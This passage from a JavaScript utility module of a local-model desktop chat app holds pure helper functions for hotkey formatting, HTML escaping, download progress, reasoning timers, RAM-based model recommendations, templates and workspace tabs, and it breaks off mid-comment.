// ui/utils.js — pure helper functions extracted from the JSX files so they
// can be unit-tested under Node's built-in `node:test` runner. The file is
// loaded as plain JavaScript (NOT text/babel) BEFORE the JSX scripts in
// index.html, so every helper is on `window` by the time any JSX runs.
//
// Dual-export pattern:
//   • In the browser: each function is assigned to `window.foo` so JSX
//     files can reference it by bare name (same lookup path as if it were
//     declared with `function foo()` inline).
//   • In Node: the same names are added to `module.exports` so test
//     files can `require('../utils.js')`.
//
// IMPORTANT: do NOT add JSX or ES `import`/`export` to this file — the
// architecture rule from CLAUDE.md ("no bundler; no module scripts") still
// applies. Plain CommonJS-on-Node + globals-on-browser is the maximum
// allowed footprint.

// ── Platform detection (cross-platform port, Phases L1 / W1) ───────────────
//
// The UI renders some affordances differently per platform — most notably
// hotkey glyphs (⌘⇧Space on macOS vs the textual "Super+Shift+Space" on
// Linux / "Win+Shift+Space" on Windows) and the visibility of features
// that are only wired up on one OS today (the overlay window is macOS +
// Windows in this build; screenshot capture is macOS only).
//
// detectPlatform() reads `navigator.userAgent` because the no-bundler UI
// can't `await` an async Tauri API at module-init time. The UA strings
// from WKWebView (mac), WebView2 (Windows), and WebKitGTK (Linux) all
// include their OS name distinctively. We default to 'macos' when no
// navigator is available (Node test runner, very old fallback) so the
// existing test fixtures that call formatHotkey() without an explicit
// platform continue to assert the macOS glyph output.
function detectPlatform() {
  if (typeof navigator === "undefined") return "macos";
  const ua = (navigator.userAgent || "").toLowerCase();
  if (ua.includes("windows")) return "windows";
  // 'android' UA also includes 'linux' — exclude it explicitly so a
  // mobile build (if we ever ship one) doesn't render desktop chrome.
  if (ua.includes("linux") && !ua.includes("android")) return "linux";
  if (ua.includes("mac")) return "macos";
  return "macos";
}

// Boolean shorthands. Cached at module init in the browser; recomputed
// every call in Node (where there's no navigator to memoise around).
const _DETECTED_PLATFORM = detectPlatform();
const IS_MAC = _DETECTED_PLATFORM === "macos";
const IS_LINUX = _DETECTED_PLATFORM === "linux";
const IS_WIN = _DETECTED_PLATFORM === "windows";

// Short labels for inline hints: "⌘↵ to send" on macOS becomes
// "Ctrl+Enter to send" on Linux / Windows. The actual keypress
// handlers throughout the UI accept either metaKey OR ctrlKey, so
// macOS Cmd+Enter and Linux/Windows Ctrl+Enter both fire — we just
// need the visible label to match what the user expects per platform.
//
// MOD_GLYPH is the *prefix*; concatenate the suffix directly:
//   `${MOD_GLYPH}K`  → "⌘K" on mac, "Ctrl+K" elsewhere
//   `${MOD_GLYPH}${ENTER_GLYPH}` → "⌘↵" on mac, "Ctrl+Enter" elsewhere
const MOD_GLYPH = IS_MAC ? "⌘" : "Ctrl+";
const ENTER_GLYPH = IS_MAC ? "↵" : "Enter";

// Note: there used to be an `OLLAMA_BASE = "http://127.0.0.1:11434"`
// constant here for direct fetch() calls to Ollama from the UI. Phase
// B (Jun 2026) routed every Ollama call through Rust Tauri commands
// — see src/ollama.rs's `OLLAMA_BASE` for the canonical address and
// the WebView2-Private-Network-Access story that motivated the move.
// The constant is now Rust-side only; the UI has no business knowing
// the address.

// ── Hotkey helpers (settings.jsx, onboarding.jsx) ──────────────────────────

// Modifier-only keypresses (e.code values for left/right Cmd/Shift/Ctrl/Alt).
// We ignore these during capture — we want the user's *actual* key, not the
// modifier they pressed first while reaching for it.
const HOTKEY_MOD_CODES = new Set([
  "MetaLeft",
  "MetaRight",
  "ShiftLeft",
  "ShiftRight",
  "ControlLeft",
  "ControlRight",
  "AltLeft",
  "AltRight",
]);

// Convert a "Super+Shift+Space"-style spec into a human-readable label
// using platform-appropriate symbols:
//   • macOS   → keyboard glyphs concatenated:  ⌘⇧Space
//   • Linux   → textual modifier names joined: Super+Shift+Space
//   • Windows → same as Linux but Super → Win: Win+Shift+Space
//
// The optional `platform` argument forces a specific platform's
// formatting — useful for unit tests that need to assert all three
// outputs without poking navigator. Defaults to the detected platform
// at module init, which preserves the existing macOS behaviour in the
// Node test runner (no navigator → defaults to 'macos').
function formatHotkey(spec, platform) {
  if (!spec) return "Not set";
  const p = platform || _DETECTED_PLATFORM;

  if (p === "macos") {
    const modGlyphs = {
      Super: "⌘",
      Cmd: "⌘",
      Command: "⌘",
      Meta: "⌘",
      Ctrl: "⌃",
      Control: "⌃",
      Alt: "⌥",
      Option: "⌥",
      Shift: "⇧",
    };
    const codeGlyphs = {
      Space: "Space",
      Enter: "↵",
      Tab: "⇥",
      Escape: "Esc",
      Backspace: "⌫",
      Delete: "⌦",
      ArrowLeft: "←",
      ArrowRight: "→",
      ArrowUp: "↑",
      ArrowDown: "↓",
      Backquote: "`",
      Minus: "−",
      Equal: "=",
      BracketLeft: "[",
      BracketRight: "]",
      Backslash: "\\",
      Semicolon: ";",
      Quote: "'",
      Comma: ",",
      Period: ".",
      Slash: "/",
    };
    return spec
      .split("+")
      .map((part) => {
        if (modGlyphs[part]) return modGlyphs[part];
        if (codeGlyphs[part]) return codeGlyphs[part];
        // KeyA / KeyB / ... — strip prefix
        if (part.startsWith("Key")) return part.slice(3);
        // Digit0 / Digit1 / ... — strip prefix
        if (part.startsWith("Digit")) return part.slice(5);
        // F1..F24 and anything else we don't handle — leave as-is
        return part;
      })
      .join("");
  }

  // Linux + Windows: textual rendering with `+` separators. The only
  // per-platform difference here is the primary-modifier label (Super
  // on Linux, Win on Windows — both map from the same Tauri "Super"
  // token in the underlying spec).
  const primaryMod = p === "windows" ? "Win" : "Super";
  const modText = {
    Super: primaryMod,
    Cmd: primaryMod,
    Command: primaryMod,
    Meta: primaryMod,
    Ctrl: "Ctrl",
    Control: "Ctrl",
    Alt: "Alt",
    Option: "Alt",
    Shift: "Shift",
  };
  const codeText = {
    Space: "Space",
    Enter: "Enter",
    Tab: "Tab",
    Escape: "Esc",
    Backspace: "Backspace",
    Delete: "Delete",
    ArrowLeft: "←",
    ArrowRight: "→",
    ArrowUp: "↑",
    ArrowDown: "↓",
    Backquote: "`",
    Minus: "−",
    Equal: "=",
    BracketLeft: "[",
    BracketRight: "]",
    Backslash: "\\",
    Semicolon: ";",
    Quote: "'",
    Comma: ",",
    Period: ".",
    Slash: "/",
  };
  return spec
    .split("+")
    .map((part) => {
      if (modText[part]) return modText[part];
      if (codeText[part]) return codeText[part];
      if (part.startsWith("Key")) return part.slice(3);
      if (part.startsWith("Digit")) return part.slice(5);
      return part;
    })
    .join("+");
}

// Capture a KeyboardEvent into a hotkey spec string. Returns null on bare
// modifier keys (so the recorder keeps listening) and null when no modifier
// is held (we require at least one modifier to avoid accidentally binding
// plain letters to global shortcuts).
function hotkeyFromEvent(e) {
  if (HOTKEY_MOD_CODES.has(e.code)) return null;
  if (!e.metaKey && !e.ctrlKey && !e.altKey && !e.shiftKey) return null;
  const parts = [];
  if (e.metaKey) parts.push("Super");
  if (e.ctrlKey) parts.push("Ctrl");
  if (e.altKey) parts.push("Alt");
  if (e.shiftKey) parts.push("Shift");
  parts.push(e.code);
  return parts.join("+");
}

// ── Markdown escaping (markdown.jsx) ───────────────────────────────────────

function escapeHtml(s) {
  return String(s)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;');
}

// HTML attribute value sanitizer — strips everything that isn't an ASCII
// identifier-safe char. Used when injecting a value into an attribute we
// build by string concatenation (citation chips); rejects rather than
// escapes so a malicious model can't smuggle a payload through an
// unfamiliar attribute context.
function escapeAttr(s) {
  return String(s).replace(/[^a-zA-Z0-9_-]/g, '');
}

// ── Time + JSON helpers (main.jsx) ─────────────────────────────────────────

// Compact relative-time formatter. Two styles via the `verbose` flag:
//   • verbose=false (default) — "now" / "5m" / "3h" / "2d"
//     Tight, scannable. Used by the sidebar ChatRow timestamp where
//     horizontal space is at a premium.
//   • verbose=true — "just now" / "5m ago" / "3h ago" / "2d ago"
//     Reads as a sentence. Used by the FilesPanel and WatchPanel rows
//     where the timestamp is part of a metadata line.
// Negative diffs (clock skew, or a future timestamp) clamp to the "now"
// branch — better than rendering "-3m ago" which would look like a bug.
function relativeTime(unixSecs, opts) {
  const verbose = !!(opts && opts.verbose);
  const diff = Math.max(0, Math.floor(Date.now() / 1000) - unixSecs);
  if (diff < 60) return verbose ? 'just now' : 'now';
  const suffix = verbose ? ' ago' : '';
  if (diff < 3600) return `${Math.floor(diff / 60)}m${suffix}`;
  if (diff < 86400) return `${Math.floor(diff / 3600)}h${suffix}`;
  return `${Math.floor(diff / 86400)}d${suffix}`;
}

function tryParseJson(s, fallback) {
  try { return JSON.parse(s); } catch (_) { return fallback; }
}

function genId() {
  return `${Date.now().toString(36)}-${Math.random().toString(36).slice(2, 7)}`;
}

// ── Model manager helpers (model-manager.jsx, overlays.jsx, overlay.jsx) ───

// Human-readable size for model bytes. Decimal units to match what
// `ollama list` and ollama.com display (a 9.6 GB model should read
// "9.6 GB" here too, not "8.9 GiB"). Formerly `fmt_size` in overlays.jsx —
// moved here for node:test coverage; do NOT re-declare it in a JSX file
// (later-loaded scripts would silently shadow this global).
function formatBytes(bytes) {
  if (!bytes) return "";
  const gb = bytes / 1e9;
  return gb >= 1 ? `${gb.toFixed(1)} GB` : `${(bytes / 1e6).toFixed(0)} MB`;
}

// Fold one /api/pull NDJSON chunk into accumulated download-progress state.
//
// Ollama reports per-LAYER progress: each `{"status":"pulling <digest>",
// "digest":"…","total":N,"completed":M}` line describes ONE blob of the
// model, and the stream interleaves layers. Tracking a single
// total/completed pair would make the progress bar jump backwards every
// time a new layer starts reporting — so we keep a digest→{total,completed}
// map and sum across it.
//
// Pure + immutable: returns a fresh state object, never mutates the input —
// safe for React's setState(prev => accumulatePullProgress(prev, chunk)).
//
//   state — previous return value, or null/undefined to start fresh
//   chunk — one parsed NDJSON object: {status?, digest?, total?,
//           completed?, error?}
//
// Returns { layers, statusLine, totalBytes, completedBytes, pct, done,
// error }. `pct` is null until the first layer reports a size (render an
// indeterminate bar until then). `done` flips on the final
// `{"status":"success"}` line — the UI must treat a stream that ends
// WITHOUT done=true as cancelled/incomplete, not as success. `error`
// carries Ollama's in-band error string (HTTP 200 + an {"error": …} line
// is how /api/pull reports a bad model name).
function accumulatePullProgress(state, chunk) {
  const prev = state || { layers: {}, statusLine: "", done: false, error: null };
  const layers = Object.assign({}, prev.layers);
  let statusLine = prev.statusLine;
  let error = prev.error;
  let done = prev.done;

  if (chunk && typeof chunk === "object") {
    if (chunk.error) error = String(chunk.error);
    if (typeof chunk.status === "string" && chunk.status) statusLine = chunk.status;
    if (chunk.digest && typeof chunk.total === "number") {
      const existing = layers[chunk.digest] || { total: 0, completed: 0 };
      layers[chunk.digest] = {
        total: chunk.total,
        // `completed` is absent on a layer's first line and must never
        // regress on later ones.
        completed: Math.max(existing.completed, chunk.completed || 0),
      };
    }
    if (chunk.status === "success") done = true;
  }

  let totalBytes = 0;
  let completedBytes = 0;
  for (const k in layers) {
    totalBytes += layers[k].total;
    completedBytes += layers[k].completed;
  }
  const pct =
    totalBytes > 0 ? Math.min(100, Math.round((completedBytes / totalBytes) * 100)) : null;
  return { layers, statusLine, totalBytes, completedBytes, pct, done, error };
}

// Fold one voice-model download chunk into display state. Whisper models are
// a single file (unlike Ollama's per-layer pull), so each chunk already
// carries cumulative {completed, total} bytes. Pure — safe in setState.
//   chunk — { completed?, total?, done?, error? }, or null to seed
// Returns { completed, total, pct, done, error }. `pct` is null until the
// total is known (render an indeterminate bar until then).
function voiceModelProgress(chunk) {
  const c = chunk || {};
  const completed = typeof c.completed === "number" ? c.completed : 0;
  const total = typeof c.total === "number" ? c.total : 0;
  const pct = total > 0 ? Math.min(100, Math.round((completed / total) * 100)) : null;
  return { completed, total, pct, done: !!c.done, error: c.error ? String(c.error) : null };
}

// Format a whole-second duration as "M:SS" for the recording timer.
//   42 → "0:42", 75 → "1:15". Negative / NaN clamps to "0:00".
function formatClock(secs) {
  const s = Math.max(0, Math.floor(Number(secs) || 0));
  const m = Math.floor(s / 60);
  const r = s % 60;
  return `${m}:${r < 10 ? "0" : ""}${r}`;
}

// Apply the thinking preference to an Ollama /api/chat request body.
//
// Reasoning models (qwen3.x, deepseek-r1, gpt-oss, …) auto-enable thinking
// in Ollama unless the request sets `think: false`, which makes chat sit
// blank while a long chain-of-thought streams into a field we don't render.
// We force it off for snappy replies.
//
// CRITICAL invariant: only set the field when the model is thinking-capable.
// Sending `think` (even false) to a NON-thinking model is a 400
// "does not support thinking" error in Ollama — so a non-capable model
// must leave the body untouched, NOT get `think: false`. Mutates and
// returns `body` for call-site convenience.
//
// The bundled engine works the other way round (0.8.0): its models never
// think unless a request opts in. `opts.rendersReasoning` marks a surface
// that shows reasoning (the main chat, compare columns); on
// `opts.backendKind === "engine"` such a request carries `think: true`,
// and the engine turns that into real thinking ONLY while Settings →
// Backend → Thinking is on (Rust owns that decision, so there is no stale
// copy of the setting here). Surfaces that pass no opts — the overlay —
// never ask, so quick lookups stay quick whatever the setting says.
function applyThinkPref(body, thinkingCapable, opts) {
  if (opts && opts.backendKind === "engine") {
    if (opts.rendersReasoning) body.think = true;
    return body;
  }
  if (thinkingCapable) body.think = false;
  return body;
}

// ── Reasoning ("thinking") bookkeeping for ONE assistant reply ────────────
//
// The stream delivers reasoning as `thinking` events, normally before the
// answer; in a tool loop a model may think again after earlier text. This
// tiny state machine accumulates the text and times each thinking phase so
// the chat can show a live block, then "Thought for 12 s". Pure — the
// caller passes the clock — and shared by the single-chat and compare
// stream consumers. State: { text, ms, openAt } (openAt = when the current
// phase started, null between phases).
function reasoningInit() {
  return { text: "", ms: 0, openAt: null };
}

// A piece of reasoning arrived. Opens a phase if none is open; a later
// phase starts on a fresh paragraph.
function reasoningAdd(r, piece, nowMs) {
  if (!piece) return r;
  const opening = r.openAt === null;
  return {
    text: r.text + (opening && r.text ? "\n\n" : "") + piece,
    ms: r.ms,
    openAt: opening ? nowMs : r.openAt,
  };
}

// The thinking phase ended — the first answer text, a tool call, or the
// end of the stream. Idempotent.
function reasoningClose(r, nowMs) {
  if (r.openAt === null) return r;
  return { text: r.text, ms: r.ms + Math.max(0, nowMs - r.openAt), openAt: null };
}

// The message fields the chat renders from. Empty when the model never
// thought, so replies without reasoning carry nothing extra. These live in
// memory only — reasoning is never persisted or sent back as history.
function reasoningFields(r) {
  if (!r || !r.text) return {};
  return { reasoning: r.text, reasoningLive: r.openAt !== null, thoughtMs: r.ms };
}

// "Thought for 12 s" — the collapsed line a finished thinking phase leaves.
function thoughtLabel(ms) {
  const s = Math.round((Number(ms) || 0) / 1000);
  if (s < 1) return "Thought for a moment";
  if (s < 60) return `Thought for ${s} s`;
  const m = Math.floor(s / 60);
  const r = s % 60;
  return r ? `Thought for ${m} min ${r} s` : `Thought for ${m} min`;
}

// 32768 → "32K". The engine's context windows are multiples of 1,024
// tokens; anything else (a custom server's odd size) reads as a plain
// grouped number.
function ctxSizeLabel(tokens) {
  const n = Number(tokens);
  if (!Number.isFinite(n) || n <= 0) return "";
  return n % 1024 === 0 ? `${n / 1024}K` : n.toLocaleString("en-US");
}

// Recommend a right-sized Gemma 4 model for the machine's RAM. Used by the
// guided first-run flow. Returns { model, approx, lowRam, unknownRam,
// reason } — `approx` is the download size, `reason` is a one-line "why"
// for the UI card.
//
// Tiers are deliberately conservative: the chosen model should load with
// headroom for the OS and the rest of the app, not max out the machine.
// The user can always pick a bigger one via "Choose a different model".
// Sizes verified against the Ollama gemma4 library (June 2026); all gemma4
// variants are multimodal (text + image). Thresholds sit just above the
// round GiB marks so a machine reporting e.g. 15.9 GiB still lands right.
const GEMMA_TIERS = [
  { maxGiB: 9,        model: "gemma4:e2b", approx: "7.2 GB", lowRam: true },
  { maxGiB: 17,       model: "gemma4:e4b", approx: "9.6 GB", lowRam: false },
  { maxGiB: 33,       model: "gemma4:12b", approx: "7.6 GB", lowRam: false },
  { maxGiB: 65,       model: "gemma4:26b", approx: "18 GB",  lowRam: false },
  { maxGiB: Infinity, model: "gemma4:31b", approx: "20 GB",  lowRam: false },
];

function recommendGemmaModel(ramBytes) {
  if (!ramBytes || ramBytes <= 0) {
    // RAM undetectable (Windows, or a probe failure). e4b is the balanced
    // "latest" default that runs on most machines.
    return {
      model: "gemma4:e4b",
      approx: "9.6 GB",
      lowRam: false,
      unknownRam: true,
      reason: "We couldn't detect your memory, so this is a safe all-round default.",
    };
  }
  const gib = ramBytes / (1024 * 1024 * 1024);
  const tier = GEMMA_TIERS.find((t) => gib < t.maxGiB) || GEMMA_TIERS[GEMMA_TIERS.length - 1];
  const gbRounded = Math.round(gib);
  const reason = tier.lowRam
    ? `Your machine has about ${gbRounded} GB of memory — this is the smallest, fastest Gemma 4 and the safest fit. It may still be tight; close other heavy apps.`
    : `Sized for your ${gbRounded} GB of memory, with headroom for the rest of your apps.`;
  return {
    model: tier.model,
    approx: tier.approx,
    lowRam: tier.lowRam,
    unknownRam: false,
    reason,
  };
}

// Recommend a right-sized chat model from the BUNDLED-ENGINE catalog for the
// machine's RAM. Unlike recommendGemmaModel (Ollama tags, hardcoded tiers)
// this is CATALOG-DRIVEN — it reads the live `engine_catalog` payload so it
// never drifts from catalog.json. Pure + unit-tested.
//
//   catalog  — array of engine_catalog entries ({id,label,purpose,minRamGb,
//              totalBytes,caps,recommended,installed,…}); chat + embed mixed
//   ramBytes — total system RAM in bytes, or null/0 when undetectable
//
// Returns { id, label, approx, vision, reason, lowRam, unknownRam } or null
// when the catalog carries no chat models. "approx" is a human GB string from
// totalBytes. Fit rule: a model qualifies when its catalog RAM floor
// (minRamGb) is ≤ actual memory. The pick is the catalog's `recommended`
// model whenever it fits; a Mac below its floor gets the LARGEST model that
// does fit. Below every floor → smallest model with a lowRam warning;
// unknown RAM → the catalog's `recommended` pick.
//
// Why not "largest that fits" everywhere (the rule until Dec 2026): the 26B's
// floor is 32 GB, so a 32 GB Mac was first offered a 15 GB download that
// takes half its memory, while the model manager led with the 12B. The
// owner judged that too big for a first install; the larger models stay one
// click away (Most capable in Settings → Models, Choose another at first
// run). The first-run gate and the model manager both call this, so they
// cannot disagree again.
//
// Only models the catalog lets us suggest take part (`suggest !== false`).
// Opt-in entries — the big dense models, the non-Gemma families — are listed
// and downloadable but never the automatic pick: "largest that fits" would
// otherwise make every 17 GB addition the first download a roomy Mac is
// offered. If a catalog marks EVERYTHING opt-in, all chat models take part
// again rather than recommending nothing.
function recommendEngineModel(catalog, ramBytes) {
  const allChat = (Array.isArray(catalog) ? catalog : []).filter(
    (m) => m && m.purpose === "chat",
  );
  if (!allChat.length) return null;
  const suggestable = allChat.filter((m) => m.suggest !== false);
  const chat = suggestable.length ? suggestable : allChat;
  const gbStr = (bytes) => `${((bytes || 0) / 1e9).toFixed(1)} GB`;
  const toCard = (m, extra) =>
    Object.assign(
      {
        id: m.id,
        label: m.label || m.id,
        approx: gbStr(m.totalBytes),
        vision: !!(m.caps && m.caps.vision),
        lowRam: false,
        unknownRam: false,
      },
      extra,
    );
  // Ascending by RAM floor, then size, so "largest that fits" is well-defined
  // even when two models share a floor.
  const asc = chat
    .slice()
    .sort(
      (a, b) =>
        a.minRamGb - b.minRamGb || (a.totalBytes || 0) - (b.totalBytes || 0),
    );
  if (!ramBytes || ramBytes <= 0) {
    // RAM undetectable (Windows, probe failure). Prefer the catalog's flagged
    // recommendation; fall back to the middle of the pack.
    const rec =
      chat.find((m) => m.recommended) || asc[Math.floor(asc.length / 2)];
    return toCard(rec, {
      unknownRam: true,
      reason:
        "We couldn't detect your memory, so this is a safe all-round default.",
    });
  }
  const gib = ramBytes / (1024 * 1024 * 1024);
  const gbRounded = Math.round(gib);
  const fits = asc.filter((m) => m.minRamGb <= gib);
  if (!fits.length) {
    // Even the smallest wants more than we have — recommend it anyway (it may
    // still run, just tight) with a warning.
    return toCard(asc[0], {
      lowRam: true,
      reason: `Your machine has about ${gbRounded} GB of memory — this is the smallest model and the safest fit. It may be tight; close other heavy apps.`,
    });
  }
  const flagged = fits.find((m) => m.recommended);
  return toCard(flagged || fits[fits.length - 1], {
    reason: `Sized for your ${gbRounded} GB of memory, with headroom for the rest of your apps.`,
  });
}

// ── Plain model names (main.jsx, settings.jsx, shell.jsx, compare-chat.jsx) ─
//
// The interface names models by what they are for, not by their ids: Fast,
// Balanced, Most capable. The three are the top of the catalog's
// suggestable ladder (the same `suggest !== false` chat models first run
// chooses from) that fit this Mac's memory, by the same "minRamGb fits"
// rule as recommendEngineModel — so the model first run would install is
// always one of the tiers (the 12B is Balanced on a 32 GB Mac, Most capable
// on a 16 GB one). Catalog-driven on purpose: no second table of ids to keep
// in step with catalog.json.
//
//   3 or more fit → fast, balanced, capable = the three largest
//   2 fit         → fast, capable
//   1 fits        → balanced
//   memory unknown → the ladder up to the catalog's `recommended` entry
//
// Returns { fast, balanced, capable }, each a catalog entry or null.
const MODEL_TIER_INFO = {
  fast: { name: 'Fast', blurb: 'Quick replies for emails and short summaries.' },
  balanced: { name: 'Balanced', blurb: 'Good answers at a comfortable speed.' },
  capable: { name: 'Most capable', blurb: 'Best on long, difficult documents. Slower.' },
};
const MODEL_TIER_ORDER = ['fast', 'balanced', 'capable'];

function modelTiers(catalog, ramBytes) {
  const out = { fast: null, balanced: null, capable: null };
  const ladder = (Array.isArray(catalog) ? catalog : [])
    .filter((m) => m && m.purpose === 'chat' && m.suggest !== false)
    .slice()
    .sort((a, b) => a.minRamGb - b.minRamGb || (a.totalBytes || 0) - (b.totalBytes || 0));
  if (!ladder.length) return out;
  let fits;
  if (!ramBytes || ramBytes <= 0) {
    const at = ladder.findIndex((m) => m.recommended);
    fits = at >= 0 ? ladder.slice(0, at + 1) : ladder.slice(0, Math.ceil(ladder.length / 2));
  } else {
    const gib = ramBytes / (1024 * 1024 * 1024);
    fits = ladder.filter((m) => m.minRamGb <= gib);
    // Even the smallest wants more than there is: offer it anyway, as
    // first run does.
    if (!fits.length) fits = [ladder[0]];
  }
  const top = fits.slice(-3);
  if (top.length >= 3) {
    out.fast = top[0];
    out.balanced = top[1];
    out.capable = top[2];
  } else if (top.length === 2) {
    out.fast = top[0];
    out.capable = top[1];
  } else {
    out.balanced = top[0];
  }
  return out;
}

// How to name a model id on screen. A tier model gets its plain name, with
// the catalog's own name as the detail ("Balanced", "Gemma 4 12B"); any
// other catalog model gets its catalog name; anything else (an Ollama tag,
// a model added from a link) is shown as it is.
function describeModel(id, tiers, catalog) {
  const key = id ? String(id) : '';
  for (const tier of MODEL_TIER_ORDER) {
    const m = tiers && tiers[tier];
    if (m && m.id === key) {
      return { id: key, tier, name: MODEL_TIER_INFO[tier].name, detail: m.label || m.id };
    }
  }
  const entry = (Array.isArray(catalog) ? catalog : []).find((m) => m && m.id === key);
  return { id: key, tier: null, name: (entry && entry.label) || key, detail: '' };
}

// How many documents a chat has attached: every file in an indexed
// folder, plus each single file. Images count as documents too.
function chatDocumentCount(attachments) {
  let n = 0;
  for (const a of Array.isArray(attachments) ? attachments : []) {
    if (!a) continue;
    n += a.kind === 'folder' ? Math.max(0, Number(a.fileCount) || 0) : 1;
  }
  return n;
}

// "1 document" / "14 documents".
function documentsLabel(n) {
  return n === 1 ? '1 document' : `${n} documents`;
}

// ── Templates ──────────────────────────────────────────────────────────────
//
// A template is a saved instruction with a name (what the app used to call
// a prompt; the files, the commands and much of the code keep that word).
// Rows come from `prompts_list`: { id, name, description, hint, tags, body,
// favorite, builtin, updatedAt }. `_virtual` rows are made in memory for a
// single chat (a Watch's notes) and are never listed.

// Starred = shown on a new chat's cards and in the + menu. `favorite` is
// "star" for a star set today; an older install stored a colour name
// there ("amber", "blue", …), which counts as starred too.
const TEMPLATE_STAR = 'star';
function isStarred(t) {
  return !!(t && t.favorite);
}

// The order every list uses: starred first, then by name.
function sortTemplates(list) {
  return (Array.isArray(list) ? list : [])
    .filter((t) => t && !t._virtual)
    .slice()
    .sort((a, b) => {
      const sa = isStarred(a) ? 0 : 1;
      const sb = isStarred(b) ? 0 : 1;
      if (sa !== sb) return sa - sb;
      return String(a.name || '').localeCompare(String(b.name || ''), undefined, { sensitivity: 'base' });
    });
}

// The starred ones, in list order. `limit` caps how many (the cards on a
// new chat show six).
function starredTemplates(list, limit) {
  const out = sortTemplates(list).filter(isStarred);
  return typeof limit === 'number' ? out.slice(0, limit) : out;
}

// Search by name or description. An empty query matches everything.
function filterTemplates(list, query) {
  const q = String(query || '').trim().toLowerCase();
  const all = sortTemplates(list);
  if (!q) return all;
  return all.filter(
    (t) =>
      String(t.name || '').toLowerCase().includes(q) ||
      String(t.description || '').toLowerCase().includes(q),
  );
}

// What the message box should say while templates are on: the hint of the
// most recently added one that has a hint. A template that is always on in
// the workspace does not speak here — nobody chose it for this chat.
function templateHint(attached, lockedIds) {
  const locked = lockedIds && typeof lockedIds.has === 'function' ? lockedIds : null;
  const list = Array.isArray(attached) ? attached : [];
  for (let i = list.length - 1; i >= 0; i--) {
    const t = list[i];
    if (!t || !t.hint || !String(t.hint).trim()) continue;
    if (locked && locked.has(t.id)) continue;
    return String(t.hint).trim();
  }
  return '';
}

// A name for a copy: "File note copy", then "File note copy 2", …
function templateCopyName(name, existingNames) {
  const base = `${String(name || 'Template').trim()} copy`;
  const taken = new Set((existingNames || []).map((n) => String(n || '').toLowerCase()));
  if (!taken.has(base.toLowerCase())) return base;
  for (let n = 2; n < 1000; n++) {
    const cand = `${base} ${n}`;
    if (!taken.has(cand.toLowerCase())) return cand;
  }
  return base;
}

// ── Private chats end with the window (main.jsx) ───────────────────────────
//
// On macOS the main window's close button hides it (lib.rs) instead of
// destroying it, so in-memory state now survives a "close". Private chats
// must not: closing the window is a reasonable way to end one, and before
// 0.8.0 it did. When Rust reports the window hidden, App closes every
// private tab in ONE step — closing them one by one through closeTab would
// compute each result from the same stale tab list.
//
//   tabs      — the open tabs, in order ([{ id, … }])
//   activeTab — id of the tab in front
//   isPrivate — (tabId) => boolean
//
// Returns { closed, tabs, activeTab, needsFresh }:
//   closed     — ids of the private tabs to drop (empty → nothing to do)
//   tabs       — the tabs that stay, order kept
//   activeTab  — the front tab afterwards: unchanged if it stays, else the
//                first remaining tab (what closeTab does), else null
//   needsFresh — true when nothing stays; the caller opens a new empty chat
function planClosePrivateTabs(tabs, activeTab, isPrivate) {
  const list = Array.isArray(tabs) ? tabs : [];
  const priv = typeof isPrivate === "function" ? isPrivate : () => false;
  const closed = list.filter((t) => t && priv(t.id)).map((t) => t.id);
  if (!closed.length) {
    return { closed, tabs: list, activeTab, needsFresh: false };
  }
  const remaining = list.filter((t) => !(t && priv(t.id)));
  const activeStays = remaining.some((t) => t.id === activeTab);
  return {
    closed,
    tabs: remaining,
    activeTab: activeStays ? activeTab : remaining.length ? remaining[0].id : null,
    needsFresh: remaining.length === 0,
  };
}

// Which chat holds the message with this id? A reply streams into the chat
// that was in front when it was sent, which need not be the front tab now —
// this finds it from the in-flight request's id (the assistant message id).
// Null when there is no such message.
function chatIdOfMessage(chats, messageId) {
  if (!messageId || !chats) return null;
  for (const id of Object.keys(chats)) {
    const msgs = (chats[id] && chats[id].messages) || [];
    if (msgs.some((m) => m && m.id === messageId)) return id;
  }
  return null;
}

// ── Workspaces (home.jsx, shell.jsx, main.jsx) ─────────────────────────────
// A workspace is a Space. "General" is every chat that has no Space; it is
// spelled `null` wherever a workspace id is passed around, and '' where one
// is used as an object key.

// The chat rows that belong to one workspace. `spaceId` null → General.
function chatsInWorkspace(chatRows, spaceId) {
  const rows = Array.isArray(chatRows) ? chatRows.filter(Boolean) : [];
  return spaceId
    ? rows.filter((c) => c.spaceId === spaceId)
    : rows.filter((c) => !c.spaceId);
}

// Per-workspace figures for the Home cards, keyed by Space id ('' for
// General): how many chats, and when one was last touched (unix seconds,
// 0 when there are none).
function workspaceSummaries(chatRows) {
  const out = {};
  for (const c of Array.isArray(chatRows) ? chatRows : []) {
    if (!c) continue;
    const key = c.spaceId || '';
    const s = out[key] || (out[key] = { chats: 0, lastActive: 0 });
    s.chats += 1;
    const at = Number(c.updatedAt || c.createdAt || 0);
    if (at > s.lastActive) s.lastActive = at;
  }
  return out;
}

// The most recently touched chats across every workspace, newest first, in
// the same item shape the sidebar rows use (bucketChatsByDate) so either
// list can hand a row to openChatInTab.
function recentChatItems(chatRows, limit) {
  const rows = (Array.isArray(chatRows) ? chatRows.filter(Boolean) : []).slice();
  rows.sort((a, b) =>
    Number(b.updatedAt || b.createdAt || 0) - Number(a.updatedAt || a.createdAt || 0));
  return rows.slice(0, limit > 0 ? limit : rows.length).map((r) => {
    let models = null;
    if (Array.isArray(r.models)) models = r.models;
    else if (typeof r.multiModels === 'string' && r.multiModels) {
      try {
        const parsed = JSON.parse(r.multiModels);
        if (Array.isArray(parsed)) models = parsed;
      } catch (_e) { /* not JSON: a single-model chat */ }
    }
    return {
      id: r.id,
      title: r.title,
      model: r.model,
      when: relativeTime(Number(r.updatedAt || r.createdAt || 0)),
      preview: r.preview || null,
      tabType: r.tabType || null,
      models,
      spaceId: r.spaceId || null,
    };
  });
}

// Which workspace an open chat is shown in: its Space, or, for a private
// chat (which never joins a Space and inherits nothing from one), the
// workspace it was started from. null = General.
function tabWorkspaceId(tab) {
  return (tab && (tab.spaceId || tab.homeSpaceId)) || null;
}

// Open chats a workspace's sidebar lists above its saved ones, because the
// saved list cannot show them: every private chat started here (never
// saved, so this row is the only way back to it), and the unsent chat in
// front (a new chat has no row until its first message).
function unsavedTabsForWorkspace(tabs, savedIds, spaceId, activeTabId) {
  const saved = savedIds instanceof Set ? savedIds : new Set(savedIds || []);
  const want = spaceId || null;
  return (Array.isArray(tabs) ? tabs : []).filter((t) => {
    if (!t || saved.has(t.id)) return false;
    if (tabWorkspaceId(t) !== want) return false;
    return !!t.ephemeral || t.id === activeTabId;
  });
}

// After a chat is closed or deleted: which of the remaining open chats to
